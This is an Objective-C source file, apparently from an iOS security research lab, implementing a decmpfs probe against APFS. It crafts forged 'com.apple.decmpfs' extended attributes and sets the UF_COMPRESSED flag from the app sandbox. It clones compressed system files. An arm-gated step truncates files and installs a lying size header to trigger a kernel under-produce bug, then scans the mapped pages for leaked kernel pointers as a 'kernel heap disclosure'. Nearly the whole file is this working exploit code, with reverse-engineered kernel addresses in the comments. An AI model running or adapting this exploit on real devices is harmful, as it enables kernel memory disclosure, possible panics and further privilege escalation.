//
//  P126BDecmpfsEngage.m — the decmpfs ENGAGE probe (note 296 §102, v2).
//
//  RE VERDICT (out/rc/DECMPFS_ENGAGE_24C65.md): decmpfs is wired on APFS
//  in 24C65; the engage gate is NOT the xattr but the APFS inode
//  internal-flags bit 0x20 — set by the create/update path (orr #0x20 @
//  0xfffffe000aa035f0) and by the CLONE path (set_decmpfs_xattr_if_needed,
//  're-using existing decmpfs xattr for new ino'). The 113910 under-produce
//  guard is ABSENT (type-1 producer 0xfffffe000ae933e4 returns SUCCESS with
//  produced < requested; the caller clamps only vs FILE SIZE).
//
//  v1 DEVICE RESULT (12/21): all routes PLAIN — and the RE PREDICTED it:
//  (a) the gate is the inode bit, which userspace setxattr/clone-of-plain
//      never sets (RE: "a test file created normally + setxattr'd has no
//      compressed inode flag, so the gate fails at bit 5");
//  (b) FATAL v1 FLAW: our xattr was a 16-byte header only — the type-1
//      validate hook (0xfffffe000ae934d0) demands
//      attr_size == uncompressed_size + 16 (type 1 = data stored VERBATIM
//      in the xattr), so even a bit-set inode would have rejected it.
//
//  v2:
//    R1-R4 (RE-CORRECTED xattr): the xattr now carries the FULL verbatim
//        payload with a DISTINCT marker (0xC2 vs the data fork's 0xB1), so
//        engage is unambiguous — if the read returns the 0xC2 pattern, the
//        kernel served the xattr payload = ENGAGED; 0xB1 = the plain fork.
//    HUNT: scan readable paths for GENUINELY compressed files (getxattr
//        'com.apple.decmpfs' succeeds) — on the DATA volume (bundle,
//        /var/containers) a find is CLONEABLE same-volume; system-volume
//        finds are logged (decmpfs is live on this build) + cross-volume
//        clonefile errno re-validated on-device (RE caveat).
//    C-ROUTE: clone a same-volume compressed find -> the clone path
//        propagates bit 0x20 + the xattr (RE: re-using existing decmpfs
//        xattr for new ino) -> read the clone (content can ONLY come from
//        decompression — the fork is empty) -> then payload-swap OUR valid
//        type-1 xattr onto the clone -> read again = FULL ENGAGE CONTROL.
//    R5 UNDERFLOW (ARM-GATED p126b_arm.txt): on the engaged product,
//        shape A = ftruncate the data fork to 0x100000 (the caller clamps
//        vs FILE SIZE, the chunk table covers only the payload -> the
//        producer under-produces -> stale-tail kernel-band scan), and
//        shape B = the v1 lie (16-byte header claiming 0x100000 — tests
//        whether an ESTABLISHED cnode re-validates on xattr replace).
//        THE 113910 KERNEL HEAP DISCLOSURE receipt = kernel-band qwords
//        above the pattern baseline.
//
//  Read-only against system state except our own Documents files. The
//  underflow arm is arm-gated (PANIC-POSSIBLE — stale page reads).
//  One tap per force-quit. hasKread stays NO (kread32 gate).
//

#import "P126BDecmpfsEngage.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"
#import "P007Board.h"

#import <Foundation/Foundation.h>
#import <fcntl.h>
#import <sys/mman.h>
#import <sys/xattr.h>
#import <sys/clonefile.h>
#import <sys/stat.h>
#import <unistd.h>
#import <string.h>
#import <errno.h>

/* clonefile is declared in sys/attr.h on the iOS SDK — no extern needed */

#define P126B_BUILD   @"p126b-decmpfs-engage-v4-magicfix"
/* v4 magic fix (12/25): 0x636d7066 stores LE bytes 66 70 6d 63 = ASCII 'fpmc'.
 * v1-v3 used 0x66706d63 -> memory bytes 63 6d 70 66 ('cmpf' reversed) = WRONG
 * magic, so decmpfs never engaged on our crafted xattrs (on macOS 15.7.8 A/B:
 * 0x636d7066 engages -> st_size=usize, pread works; 0x66706d63 leaves st_size=0
 * and pread=0). P126's type-4 seed used 0x636d7066 and is unaffected; P126B's
 * v1-v3 type-1 engage/PLAIN verdicts must be re-run under this fixed magic. */
#define P126B_MAGIC   0x636d7066   /* LE memory bytes 'fpmc' (verified empirically) */
#define P126B_FILE_SZ 0x8000
/* v4 inline-size fix: type-1 verbatim xattr must fit APFS's inline xattr budget.
 * Measured on macOS 15.7.8 (12/25): usize 512..3072 engage (UF_COMPRESSED stays,
 * st_size==usize, xattr payload served); usize >=3800 silently declines at
 * chflags time (setxattr=0, chflags=0, yet UF_COMPRESSED is cleared and st_size
 * stays fork size). P126B's old 0x8000 (32768B) was far past that budget. */
#define P126B_CLAIMED 2048         /* R1-R4: inline-safe honest claim == payload size */
#define P126B_BIG     0x100000     /* R5: the claimed/expanded size */

static int g_fd = -1;
static void L(NSString *s) {
    const char *c = s.UTF8String;
    if (g_fd >= 0 && c) { write(g_fd, c, strlen(c)); write(g_fd, "\n", 1); fcntl(g_fd, F_FULLFSYNC); }
}
static int p126b_band(uint64_t q) {
    uint64_t hi = q >> 32;
    if (hi == 0xfffffe00) return 1;
    if (hi >= 0xffffffe0 && hi <= 0xffffffee) return 2;
    if ((q >> 36) == 0xfffffff) return 3;
    return 0;
}
/* ---- v2: the two marker patterns ----
   data fork  = P: b[0]=blk&0xff, b[1]=0xB1, fill 0xA0^(blk&0xff)
   xattr payl = X: b[0]=blk&0xff, b[1]=0xC2, fill 0x5A^(blk&0xff)
   A read returning X markers = the kernel served the XATTR payload
   (transparent decompression ENGAGED). P markers = the plain fork. */
static void p126b_patP(uint8_t *b, uint32_t blk) {
    for (int i = 0; i < 0x100; i++) b[i] = (uint8_t)(0xA0 ^ (blk & 0xff));
    b[0] = (uint8_t)(blk & 0xff); b[1] = 0xB1;
}
static void p126b_patX(uint8_t *b, uint32_t blk) {
    for (int i = 0; i < 0x100; i++) b[i] = (uint8_t)(0x5A ^ (blk & 0xff));
    b[0] = (uint8_t)(blk & 0xff); b[1] = 0xC2;
}
static BOOL p126b_setxattr_payload(NSString *path, uint64_t claimed);
/* craft: data fork = P pattern; xattr = 16-byte header + FULL X payload
   (attr_size == claimed + 16 — the type-1 validate contract). */
static BOOL p126b_craft(NSString *path, uint64_t claimed) {
    const char *p = path.fileSystemRepresentation;
    int fd = open(p, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd < 0) return NO;
    for (uint32_t blk = 0; blk < P126B_FILE_SZ / 0x100; blk++) {
        uint8_t b[0x100]; p126b_patP(b, blk);
        if (write(fd, b, sizeof b) != sizeof b) { close(fd); return NO; }
    }
    close(fd);
    return p126b_setxattr_payload(path, claimed);
}
/* v2: write the VALID type-1 xattr — header + verbatim X payload of
   exactly `claimed` bytes (validate: attr_size == uncompressed_size+16). */
static BOOL p126b_setxattr_payload(NSString *path, uint64_t claimed) {
    const char *p = path.fileSystemRepresentation;
    uint8_t attr[16 + P126B_FILE_SZ];
    memset(attr, 0, sizeof attr);
    uint32_t magic = P126B_MAGIC, type = 1;
    memcpy(attr, &magic, 4); memcpy(attr + 4, &type, 4);
    memcpy(attr + 8, &claimed, 8);
    for (uint32_t blk = 0; blk < claimed / 0x100 && blk < P126B_FILE_SZ / 0x100; blk++)
        p126b_patX(attr + 16 + blk * 0x100, blk);
    return setxattr(p, "com.apple.decmpfs", attr, 16 + (size_t)claimed, 0, 0) == 0;
}
/* mmap-read the file and classify: PLAIN (fork intact) vs ENGAGED (the
   xattr payload was served). Counts P-blocks, X-blocks, other-divergent,
   and kernel-band qwords. */
static NSString *p126b_read(NSString *path, int *pBlocks, int *xBlocks, int *divOut,
                            int *bandOut, uint64_t *firstBandQ) {
    const char *p = path.fileSystemRepresentation;
    *pBlocks = 0; *xBlocks = 0; *divOut = 0; *bandOut = 0; *firstBandQ = 0;
    int fd = open(p, O_RDONLY);
    if (fd < 0) return @"open-failed";
    struct stat st = {0};
    fstat(fd, &st);
    size_t sz = (size_t)st.st_size;
    if (sz == 0) { close(fd); return @"empty-fork"; }
    if (sz > P126B_BIG) sz = P126B_BIG;
    void *m = mmap(NULL, sz, PROT_READ, MAP_SHARED, fd, 0);
    close(fd);
    if (m == MAP_FAILED) return @"mmap-failed";
    volatile uint8_t *touch = (volatile uint8_t *)m;
    uint64_t sum = 0;
    for (size_t i = 0; i < sz; i += 0x400) sum += touch[i];
    sum += touch[sz - 1];
    (void)sum;
    const uint8_t *b = (const uint8_t *)m;
    for (uint32_t blk = 0; blk < sz / 0x100; blk++) {
        if (b[blk * 0x100 + 1] == 0xB1) (*pBlocks)++;
        else if (b[blk * 0x100 + 1] == 0xC2) (*xBlocks)++;
        else (*divOut)++;
    }
    const uint64_t *qs = (const uint64_t *)m;
    for (size_t i = 0; i < sz / 8; i++) {
        if (p126b_band(qs[i])) { if (!*bandOut) *firstBandQ = qs[i]; (*bandOut)++; }
    }
    munmap(m, sz);
    if (*xBlocks > 0) return @"ENGAGED-XATTR";
    if (*divOut > 0) return @"ENGAGED-DIVERGENT";
    return @"PLAIN";
}
/* the R5 underflow read (ARM-GATED): mmap the claimed range, fault every
   page (pagein -> producer), scan for kernel-band qwords above baseline. */
static void p126b_underflow(NSString *path, uint64_t range, int baseline) {
    const char *p = path.fileSystemRepresentation;
    L([NSString stringWithFormat:@"  [R5] underflow arm: range 0x%llx (baseline band=%d)",
       (unsigned long long)range, baseline]);
    int fd = open(p, O_RDONLY);
    if (fd < 0) { L(@"  [R5] open failed"); return; }
    void *m = mmap(NULL, (size_t)range, PROT_READ, MAP_SHARED, fd, 0);
    close(fd);
    if (m == MAP_FAILED) {
        L([NSString stringWithFormat:@"  [R5] mmap of 0x%llx failed errno=%d — the kernel clamped "
                                    @"(the honest negative shape)", (unsigned long long)range, errno]);
        return;
    }
    volatile uint8_t *touch = (volatile uint8_t *)m;
    for (uint64_t i = 0; i < range; i += 0x400) { uint8_t v = touch[i]; (void)v; }
    int band = 0; uint64_t firstQ = 0;
    const uint64_t *qs = (const uint64_t *)m;
    for (uint64_t i = 0; i < range / 8; i++) {
        if (p126b_band(qs[i])) { if (!firstQ) firstQ = qs[i]; band++; }
    }
    int over = band - baseline;
    L([NSString stringWithFormat:@"  [R5] scan: kernel-band qwords=%d (baseline %d, over-baseline %d) "
                                @"first=0x%016llx — over>0 = THE 113910 KERNEL HEAP DISCLOSURE receipt "
                                @"(under-produced pages carrying stale kernel contents). hasKread stays "
                                @"NO until the kread32 gate.",
       band, baseline, over, (unsigned long long)firstQ]);
    if (over > 0) {
        [[P007Board shared] recordReceipt:@"kernel_heap_disclosure_113910"
                                  detail:[NSString stringWithFormat:@"over-baseline band qwords=%d first=0x%llx",
                                          over, (unsigned long long)firstQ]
                                 artifact:@"p126b_decmpfs_log.txt"
                                  source:@"p126b"];
    }
    munmap(m, (size_t)range);
}
/* ---- v2 HUNT: find genuinely compressed files (decmpfs xattr present) ----
   Same-volume finds (data volume) are cloneable; system-volume finds prove
   decmpfs is live and re-validate the cross-volume clone errno on-device. */
static NSArray *g_huntRoots(void) {
    NSString *bundle = [[NSBundle mainBundle] bundlePath];
    return @[
        @[@(1), bundle ?: @"", @"app-bundle(data-vol)"],
        @[@(1), @"/private/var/containers/Bundle/Application", @"containers(data-vol)"],
        @[@(1), @"/private/var/MobileSoftwareUpdate", @"msu(data-vol?)"],
        @[@(0), @"/System/Library/Fonts", @"fonts(sys-vol)"],
        @[@(0), @"/System/Library/CoreServices", @"coreservices(sys-vol)"],
        @[@(0), @"/System/Library/Audio/UISounds", @"uisounds(sys-vol)"],
        @[@(0), @"/System/Library/AccessibilityBundles", @"axb(sys-vol)"],
        @[@(0), @"/System/Library/KeyboardDatabases", @"kbd(sys-vol)"],
        @[@(0), @"/System/Library/TextInput", @"textinput(sys-vol)"],
    ];
}
static void p126b_hunt(NSString *docs, NSString **sameVolFind, int *scannedOut) {
    NSFileManager *fm = [NSFileManager defaultManager];
    int scanned = 0, denied = 0, found = 0;
    *sameVolFind = nil;
    NSMutableArray *finds = [NSMutableArray array];
    for (NSArray *root in g_huntRoots()) {
        BOOL dataVol = [root[0] boolValue];
        NSString *path = root[1], *label = root[2];
        if (path.length == 0) continue;
        /* depth-2 enumeration, capped */
        NSMutableArray *stack = [NSMutableArray arrayWithObject:@[path, @0]];
        int rootScanned = 0;
        while (stack.count && rootScanned < 600 && scanned < 4000) {
            NSArray *top = stack[0]; [stack removeObjectAtIndex:0];
            NSString *dir = top[0]; NSInteger depth = [top[1] integerValue];
            NSArray *ents = [fm contentsOfDirectoryAtPath:dir error:nil];
            if (!ents) { denied++; continue; }
            for (NSString *e in ents) {
                if (rootScanned >= 600 || scanned >= 4000) break;
                NSString *full = [dir stringByAppendingPathComponent:e];
                rootScanned++; scanned++;
                BOOL isDir = NO;
                if (![fm fileExistsAtPath:full isDirectory:&isDir]) continue;
                if (isDir) {
                    if (depth < 1) [stack addObject:@[full, @(depth + 1)]];
                    continue;
                }
                ssize_t xs = getxattr(full.fileSystemRepresentation, "com.apple.decmpfs", NULL, 0, 0, 0);
                if (xs >= 0) {
                    found++;
                    uint8_t hdr[24] = {0};
                    uint32_t type = 0; uint64_t usize = 0;
                    getxattr(full.fileSystemRepresentation, "com.apple.decmpfs", hdr, sizeof hdr, 0, 0);
                    memcpy(&type, hdr + 4, 4); memcpy(&usize, hdr + 8, 8);
                    NSString *line = [NSString stringWithFormat:@"  %@ type=%u usize=%llu %@",
                                      full, type, (unsigned long long)usize,
                                      dataVol ? @"<< DATA-VOLUME (CLONEABLE)" : @"(sys-vol)"];
                    L(line);
                    [finds addObject:full];
                    if (dataVol && !*sameVolFind) *sameVolFind = full;
                }
            }
        }
        L([NSString stringWithFormat:@"[hunt] %@: scanned<=600 entries, denied-subs so far=%d, finds=%d",
           label, denied, found]);
    }
    *scannedOut = scanned;
    L([NSString stringWithFormat:@"[hunt] total scanned=%d denied=%d COMPRESSED FINDS=%d%@",
       scanned, denied, found, *sameVolFind ? @" — SAME-VOLUME FIND (the clone route is LIVE)" :
       @" (no same-volume find — the clone route needs another compressed source)"]);
    if (found > 0) {
        [[P007Board shared] recordReceipt:@"decmpfs_compressed_files_found"
                                  detail:[NSString stringWithFormat:@"finds=%d same-volume=%@", found,
                                          *sameVolFind ?: @"none"]
                                 artifact:@"p126b_decmpfs_log.txt"
                                  source:@"p126b"];
    }
}

@implementation P126BDecmpfsEngage

+ (NSString *)tap {
    NSMutableString *log = [NSMutableString string];
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject ?: @"" copy];
    int lfd = open([docs stringByAppendingPathComponent:@"p126b_decmpfs_log.txt"].fileSystemRepresentation,
                   O_CREAT | O_WRONLY | O_TRUNC, 0644);
    g_fd = lfd;
    void (^O)(NSString *) = ^(NSString *s) { [log appendString:s]; [log appendString:@"\n"]; L(s); };

    O([NSString stringWithFormat:@"=== p126b session %@ BUILD %@ ===",
       LabLocalMilitaryNow() ?: @"?", P126B_BUILD]);
    O([NSString stringWithFormat:@"machine %@  os %@", [LabDeviceProfile machine] ?: @"?",
       [LabDeviceProfile osversion] ?: @"?"]);
    O(@"DECMPFS ENGAGE PROBE v3 (RE: DECMPFS_ENGAGE_24C65.md; external xref: Willenborg's public PoC "
      @"engages via chflags(path, 0x20)): v1 all-PLAIN was PREDICTED by the RE — the gate is the inode "
      @"bit 0x20 (userspace setxattr and clone-of-plain never set it) AND our v1 xattr was invalid "
      @"(type-1 validate demands attr_size == uncompressed_size+16). v3 adds R0 = chflags(UF_COMPRESSED) "
      @"on the R1 file (the A/B on one inode), plus the HUNT for genuinely compressed files (a "
      @"same-volume find is cloneable = the RE clone route). R5 ARM-GATED underflow. One tap per "
      @"force-quit. hasKread NO.");

    NSFileManager *fm = [NSFileManager defaultManager];
    BOOL arm = [fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p126b_arm.txt"]];
    O([NSString stringWithFormat:@"[arm] R5 (underflow) %@", arm ? @"ARMED" : @"off (p126b_arm.txt to arm)"]);

    NSString *fa = [docs stringByAppendingPathComponent:@"dcf_a.bin"];
    NSString *fb = [docs stringByAppendingPathComponent:@"dcf_b.bin"];
    NSString *fc = [docs stringByAppendingPathComponent:@"dcf_c.bin"];
    NSString *fdst = [docs stringByAppendingPathComponent:@"dcf_d.bin"];
    NSString *fsrc = [docs stringByAppendingPathComponent:@"dcf_src.bin"];

    /* ---- HUNT: genuinely compressed files on readable paths ---- */
    O(@"[hunt] scanning readable roots for 'com.apple.decmpfs' (compressed files)…");
    NSString *sameVol = nil; int scanned = 0;
    @try { p126b_hunt(docs, &sameVol, &scanned); }
    @catch (NSException *ex) { O([NSString stringWithFormat:@"[hunt] exception %@ — continuing", ex.name]); }
    NSString *engagedProduct = nil;   /* the R5 target once engaged */

    /* ---- C-ROUTE: clone a same-volume compressed find (RE clone route) ---- */
    if (sameVol) {
        [fm removeItemAtPath:fsrc error:nil];
        int cc = clonefile(sameVol.fileSystemRepresentation, fsrc.fileSystemRepresentation, 0);
        O([NSString stringWithFormat:@"[C] clonefile(compressed src -> dcf_src.bin) -> %d (%@)", cc,
           cc == 0 ? @"CLONED — the clone path re-uses the decmpfs xattr for the new ino" :
           [NSString stringWithFormat:@"errno=%d", errno]]);
        if (cc == 0) {
            /* the clone's fork is EMPTY (compressed files live in the xattr) —
               any content can ONLY come from transparent decompression */
            uint8_t orig[0x100], cl[0x100];
            ssize_t ro = pread(open(sameVol.fileSystemRepresentation, O_RDONLY), orig, 0x100, 0);
            int cfd = open(fsrc.fileSystemRepresentation, O_RDONLY);
            ssize_t rc = pread(cfd, cl, 0x100, 0);
            if (rc > 0 && ro > 0 && rc == ro && memcmp(orig, cl, (size_t)rc) == 0) {
                O(@"=== CLONE-ENGAGE RECEIPT: the clone serves the ORIGINAL's decompressed content — "
                  @"bit 0x20 + xattr propagated through the clone path, transparent decompression "
                  @"ENGAGED on an inode WE own. ===");
                [[P007Board shared] recordReceipt:@"decmpfs_clone_engage"
                                          detail:@"clone of a compressed file engages transparent decompression"
                                         artifact:@"p126b_decmpfs_log.txt"
                                          source:@"p126b"];
                /* payload swap: OUR valid type-1 xattr (X-marker payload) on the engaged clone */
                if (p126b_setxattr_payload(fsrc, P126B_CLAIMED)) {
                    int pB = 0, xB = 0, dv = 0, bd = 0; uint64_t fq = 0;
                    NSString *sw = p126b_read(fsrc, &pB, &xB, &dv, &bd, &fq);
                    O([NSString stringWithFormat:@"[C] payload-swap read: %@ (P=%d X=%d div=%d)", sw, pB, xB, dv]);
                    if ([sw hasPrefix:@"ENGAGED"]) {
                        O(@"=== FULL ENGAGE CONTROL: OUR xattr payload is served through the kernel "
                          @"type-1 producer on an inode we own — the R5 underflow is now one arm away. ===");
                        [[P007Board shared] recordReceipt:@"decmpfs_full_control"
                                                  detail:@"our type-1 xattr payload served via the kernel producer on our clone"
                                                 artifact:@"p126b_decmpfs_log.txt"
                                                  source:@"p126b"];
                        engagedProduct = fsrc;
                    } else {
                        O(@"[C] payload swap did not serve (cnode re-validation on xattr replace?) — "
                          @"the original payload still controls");
                    }
                }
            } else {
                O([NSString stringWithFormat:@"[C] clone read: %ld bytes vs original %ld — empty/zero fork "
                                            @"= the bit did NOT propagate through clonefile (honest negative)",
                   (long)rc, (long)ro]);
            }
            if (cfd >= 0) close(cfd);
        }
    } else {
        O(@"[C] no same-volume compressed source — the clone route is parked pending one");
    }

    /* ---- R1: baseline, RE-CORRECTED xattr (valid: payload in the xattr) ---- */
    [fm removeItemAtPath:fa error:nil]; [fm removeItemAtPath:fb error:nil];
    [fm removeItemAtPath:fc error:nil]; [fm removeItemAtPath:fdst error:nil];
    if (!p126b_craft(fa, P126B_CLAIMED)) { O(@"[-] craft failed (setxattr denied?)"); if (lfd>=0) close(lfd); return log; }
    O(@"[R1] crafted dcf_a.bin: fork=P-pattern(0xB1), xattr=VALID type-1 (0xC2 payload, attr=claimed+16)");
    int p1 = 0, x1 = 0, d1 = 0, b1 = 0; uint64_t q1 = 0;
    NSString *r1 = p126b_read(fa, &p1, &x1, &d1, &b1, &q1);
    O([NSString stringWithFormat:@"[R1] read: %@ (P=%d X=%d div=%d kernel-band=%d — band is the pattern "
                                @"baseline for R5)", r1, p1, x1, d1, b1]);
    int baseline = b1;

    /* ---- R0: the chflags(UF_COMPRESSED) engage route (v3; external xref
       Unit 4 / novel-connection #1) — Willenborg's public PoC (CVE-2026-
       112520, "Bytes from the Abyss") sets the decmpfs gate with
       chflags(path, 0x20); the XNU chflags man page calls the compressed
       shape 'undefined behaviour' rather than a clean denial, and NO probe
       of ours has ever tried it. Same file as R1 = a perfect A/B on ONE
       inode: R1 read it plain, now set the flag and read again. If R0
       engages, R2's clonefile below becomes the RE clone route on OUR OWN
       compressed file (bit + xattr propagate) — the hunt is bypassed. */
    {
        errno = 0;
        int cf = chflags(fa.fileSystemRepresentation, 0x20 /* UF_COMPRESSED */);
        O([NSString stringWithFormat:@"[R0] chflags(a, 0x20 UF_COMPRESSED) -> %d errno=%d", cf, errno]);
        if (cf == 0) {
            struct stat st = {0};
            stat(fa.fileSystemRepresentation, &st);
            O([NSString stringWithFormat:@"[R0] stat: st_flags=0x%x size=%lld (0x8000 expected if the "
                                        @"size view holds)", (unsigned)st.st_flags, (long long)st.st_size]);
            int p0 = 0, x0 = 0, d0 = 0, b0 = 0; uint64_t q0 = 0;
            NSString *r0 = p126b_read(fa, &p0, &x0, &d0, &b0, &q0);
            O([NSString stringWithFormat:@"[R0] read-after-chflags: %@ (P=%d X=%d div=%d kernel-band=%d)",
               r0, p0, x0, d0, b0]);
            if ([r0 hasPrefix:@"ENGAGED"]) {
                O(@"=== CHFLAGS-ENGAGE RECEIPT: the gate is user-settable from the app sandbox — "
                  @"transparent decompression engaged WITHOUT any compressed source file. The "
                  @"decmpfs read prong opens: R5 (arm-gated) is the 113910 under-produce. ===");
                [[P007Board shared] recordReceipt:@"decmpfs_chflags_engage"
                                          detail:@"chflags(UF_COMPRESSED) set the engage gate from the app sandbox"
                                         artifact:@"p126b_decmpfs_log.txt"
                                          source:@"p126b"];
                engagedProduct = fa;
            }
        }
    }

    /* ---- R2: clonefile (of the xattr-bearing file — the RE clone path) ---- */
    int cr = clonefile(fa.fileSystemRepresentation, fb.fileSystemRepresentation, 0);
    O([NSString stringWithFormat:@"[R2] clonefile(a->b) -> %d (%@)", cr, cr == 0 ? @"cloned" :
        [NSString stringWithFormat:@"errno=%d", errno]]);
    if (cr == 0) {
        int p2 = 0, x2 = 0, d2 = 0, b2 = 0; uint64_t q2 = 0;
        NSString *r2 = p126b_read(fb, &p2, &x2, &d2, &b2, &q2);
        O([NSString stringWithFormat:@"[R2] read CLONE: %@ (P=%d X=%d div=%d kernel-band=%d)", r2, p2, x2, d2, b2]);
        if ([r2 hasPrefix:@"ENGAGED"]) {
            O(@"=== ENGAGE RECEIPT via clonefile — the APFS clone path set inode bit 0x20 and the "
              @"producer served the XATTR payload. Route found. ===");
            [[P007Board shared] recordReceipt:@"decmpfs_clone_engage"
                                      detail:@"clonefile of an xattr-bearing plain file engaged"
                                     artifact:@"p126b_decmpfs_log.txt"
                                      source:@"p126b"];
            if (!engagedProduct) engagedProduct = fb;
        }
    }

    /* ---- R3: NSFileManager copy (framework clone route) ---- */
    NSError *err = nil;
    if ([[NSFileManager defaultManager] copyItemAtPath:fa toPath:fc error:&err]) {
        int p3 = 0, x3 = 0, d3 = 0, b3 = 0; uint64_t q3 = 0;
        NSString *r3 = p126b_read(fc, &p3, &x3, &d3, &b3, &q3);
        O([NSString stringWithFormat:@"[R3] read NSFileManager-copy: %@ (P=%d X=%d div=%d kernel-band=%d)",
           r3, p3, x3, d3, b3]);
        if ([r3 hasPrefix:@"ENGAGED"]) {
            O(@"=== ENGAGE RECEIPT via NSFileManager copy ===");
            if (!engagedProduct) engagedProduct = fc;
        }
    } else {
        O([NSString stringWithFormat:@"[R3] copy failed: %@", err.localizedDescription]);
    }

    /* ---- R4: xattr-after-clone (plain file cloned, then valid xattr set) ---- */
    if (cr == 0) {
        NSString *fp = [docs stringByAppendingPathComponent:@"dcf_p.bin"];
        [fm removeItemAtPath:fp error:nil];
        p126b_craft(fp, P126B_CLAIMED);
        removexattr(fp.fileSystemRepresentation, "com.apple.decmpfs", 0);   /* make it plain */
        int cr4 = clonefile(fp.fileSystemRepresentation, fdst.fileSystemRepresentation, 0);
        if (cr4 == 0) {
            if (p126b_setxattr_payload(fdst, P126B_CLAIMED)) {
                int p4 = 0, x4 = 0, d4 = 0, b4 = 0; uint64_t q4 = 0;
                NSString *r4 = p126b_read(fdst, &p4, &x4, &d4, &b4, &q4);
                O([NSString stringWithFormat:@"[R4] read xattr-after-clone: %@ (P=%d X=%d div=%d kernel-band=%d)",
                   r4, p4, x4, d4, b4]);
                if ([r4 hasPrefix:@"ENGAGED"]) {
                    O(@"=== ENGAGE RECEIPT via xattr-after-clone ===");
                    if (!engagedProduct) engagedProduct = fdst;
                }
            }
        } else {
            O([NSString stringWithFormat:@"[R4] clone failed errno=%d", errno]);
        }
    }

    /* ---- R5: the ARM-GATED underflow (on the engaged product if any) ---- */
    if (arm) {
        NSString *best = engagedProduct ?: fb;   /* default: the clonefile product */
        O([NSString stringWithFormat:@"[R5] target=%@ (engaged=%@)", best,
           engagedProduct ? @"YES" : @"no — underflow on a non-engaged product tests the raw shapes"]);
        /* shape A: ftruncate the data fork to 0x100000 — the caller clamps the
           pagein vs FILE SIZE (0xfffffe000ae95d6c 'cmp x10, x24'), the chunk
           table covers only the xattr payload -> under-produce -> stale tail */
        int tfd = open(best.fileSystemRepresentation, O_WRONLY);
        if (tfd >= 0) {
            int tr = ftruncate(tfd, P126B_BIG);
            struct stat st = {0}; fstat(tfd, &st); close(tfd);
            O([NSString stringWithFormat:@"  [R5-A] ftruncate->0x100000: %d; stat size now %lld — "
                                        @"the file-size the clamp uses", tr, (long long)st.st_size]);
            p126b_underflow(best, P126B_BIG, baseline);
        }
        /* shape B: the v1 lie — 16-byte header claiming 0x100000 with no
           payload. On an ESTABLISHED cnode: does xattr replace re-validate?
           If not, the claimed size feeds the clamp with a 16-byte chunk
           table = the maximal under-produce. */
        struct { uint32_t magic; uint32_t type; uint64_t usize; } lie = { P126B_MAGIC, 1, P126B_BIG };
        int sx = setxattr(best.fileSystemRepresentation, "com.apple.decmpfs", &lie, sizeof lie, 0, 0);
        O([NSString stringWithFormat:@"  [R5-B] lie-xattr (header claims 0x100000, payload 0): setxattr=%d", sx]);
        if (sx == 0) p126b_underflow(best, P126B_BIG, baseline);
    }

    O(@"hasKread=NO (kread32 gate). Panic = receipt (.ips first).");
    if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
    return log;
}

@end
